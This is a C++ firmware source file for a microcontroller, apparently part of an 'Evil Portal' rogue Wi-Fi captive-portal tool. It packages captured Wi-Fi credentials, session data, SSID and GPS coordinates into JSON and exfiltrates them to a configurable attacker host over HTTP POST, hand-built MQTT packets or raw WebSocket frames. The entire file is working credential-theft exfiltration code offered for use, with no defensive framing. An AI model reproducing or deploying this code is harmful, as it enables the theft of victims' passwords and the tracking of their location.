#include "portal2_exfil.h"
#include "portal2_types.h"
#include <HTTPClient.h>
#include <WiFi.h>
#include <WiFiClient.h>

extern EvilPortal2Settings portal2Settings;

static String portal2JsonEscape(const String &in) {
    String out;
    out.reserve(in.length() + 8);
    for (size_t i = 0; i < in.length(); i++) {
        char c = in[i];
        if (c == '"') out += "\\\"";
        else if (c == '\\') out += "\\\\";
        else if (c == '\n') out += "\\n";
        else out += c;
    }
    return out;
}

static String portal2BuildPayload(
    const String &ssid, const String &vendor, const String &credsLine, const Portal2GeoFix &geo,
    const String &session
) {
    String json = "{";
    json += "\"model\":\"" PORTAL2_MODEL_NAME "\",";
    json += "\"ssid\":\"" + portal2JsonEscape(ssid) + "\",";
    json += "\"vendor\":\"" + portal2JsonEscape(vendor) + "\",";
    json += "\"creds\":\"" + portal2JsonEscape(credsLine) + "\",";
    json += "\"session\":\"" + portal2JsonEscape(session) + "\",";
    json += "\"ts\":" + String(millis()) + ",";
    if (geo.valid) {
        json += "\"lat\":" + String(geo.lat, 6) + ",";
        json += "\"lng\":" + String(geo.lng, 6) + ",";
        json += "\"alt\":" + String(geo.alt, 1) + ",";
    }
    json += "\"geo\":" + String(geo.valid ? "true" : "false");
    json += "}";
    return json;
}

static bool portal2ExfilHttp(const String &payload) {
    if (portal2Settings.exfilHost.length() == 0) return false;

    HTTPClient http;
    String url = "http://" + portal2Settings.exfilHost + ":" + String(portal2Settings.exfilPort) +
                 portal2Settings.exfilPath;
    http.begin(url);
    http.addHeader("Content-Type", "application/json");
    const int code = http.POST(payload);
    http.end();
    return code > 0 && code < 400;
}

static void portal2WriteUtf8(WiFiClient &client, const String &s) {
    for (size_t i = 0; i < s.length(); i++) client.write((uint8_t)s[i]);
}

static bool portal2ExfilMqtt(const String &payload) {
    WiFiClient client;
    if (!client.connect(portal2Settings.exfilHost.c_str(), portal2Settings.exfilPort, 4000)) return false;

    String clientId = "evilware-" + String((uint32_t)ESP.getEfuseMac(), HEX);
    uint8_t connectPkt[128];
    int pos = 0;
    connectPkt[pos++] = 0x10;
    int remStart = pos;
    connectPkt[pos++] = 0x00;
    connectPkt[pos++] = 0x00;
    connectPkt[pos++] = 0x04;
    memcpy(&connectPkt[pos], "MQTT", 4);
    pos += 4;
    connectPkt[pos++] = 0x04;
    connectPkt[pos++] = 0x02;
    connectPkt[pos++] = 0x00;
    connectPkt[pos++] = 0x3c;
    connectPkt[pos++] = (uint8_t)clientId.length();
    memcpy(&connectPkt[pos], clientId.c_str(), clientId.length());
    pos += clientId.length();
    connectPkt[remStart] = (uint8_t)(pos - 2);

    client.write(connectPkt, pos);
    delay(50);
    if (!client.available()) {
        client.stop();
        return false;
    }
    client.read();

    const String &topic = portal2Settings.exfilTopic;
    uint8_t header[2] = {0x30, 0x00};
    uint8_t varHdr[256];
    int vpos = 0;
    varHdr[vpos++] = (uint8_t)(topic.length() >> 8);
    varHdr[vpos++] = (uint8_t)(topic.length() & 0xFF);
    memcpy(&varHdr[vpos], topic.c_str(), topic.length());
    vpos += topic.length();
    header[1] = (uint8_t)(vpos + payload.length());
    client.write(header, 2);
    client.write(varHdr, vpos);
    portal2WriteUtf8(client, payload);
    delay(30);
    client.stop();
    return true;
}

static bool portal2ExfilWebSocket(const String &payload) {
    WiFiClient client;
    if (!client.connect(portal2Settings.exfilHost.c_str(), portal2Settings.exfilPort, 4000)) return false;

    client.print("GET ");
    client.print(portal2Settings.exfilPath);
    client.print(" HTTP/1.1\r\nHost: ");
    client.print(portal2Settings.exfilHost);
    client.print("\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: ");
    client.print("dGhlIHNhbXBsZSBub25jZQ==");
    client.print("\r\nSec-WebSocket-Version: 13\r\n\r\n");

    unsigned long t = millis();
    while (client.connected() && millis() - t < 3000) {
        if (client.available()) break;
        delay(10);
    }
    while (client.available()) client.read();

    const size_t len = payload.length();
    uint8_t frame[6];
    frame[0] = 0x81;
    if (len <= 125) {
        frame[1] = (uint8_t)len;
        client.write(frame, 2);
    } else {
        frame[1] = 126;
        frame[2] = (uint8_t)((len >> 8) & 0xFF);
        frame[3] = (uint8_t)(len & 0xFF);
        client.write(frame, 4);
    }
    portal2WriteUtf8(client, payload);
    delay(40);
    client.stop();
    return true;
}

bool portal2ExfilCapture(
    const String &ssid, const String &vendor, const String &credsLine, const Portal2GeoFix &geo,
    const String &session
) {
    if (!portal2Settings.exfilEnabled || portal2Settings.exfilMode == PORTAL2_EXFIL_OFF) return false;
    if (WiFi.status() != WL_CONNECTED && WiFi.getMode() != WIFI_MODE_APSTA) return false;

    const String payload = portal2BuildPayload(ssid, vendor, credsLine, geo, session);
    switch (portal2Settings.exfilMode) {
        case PORTAL2_EXFIL_HTTP: return portal2ExfilHttp(payload);
        case PORTAL2_EXFIL_MQTT: return portal2ExfilMqtt(payload);
        case PORTAL2_EXFIL_WS: return portal2ExfilWebSocket(payload);
        default: return false;
    }
}
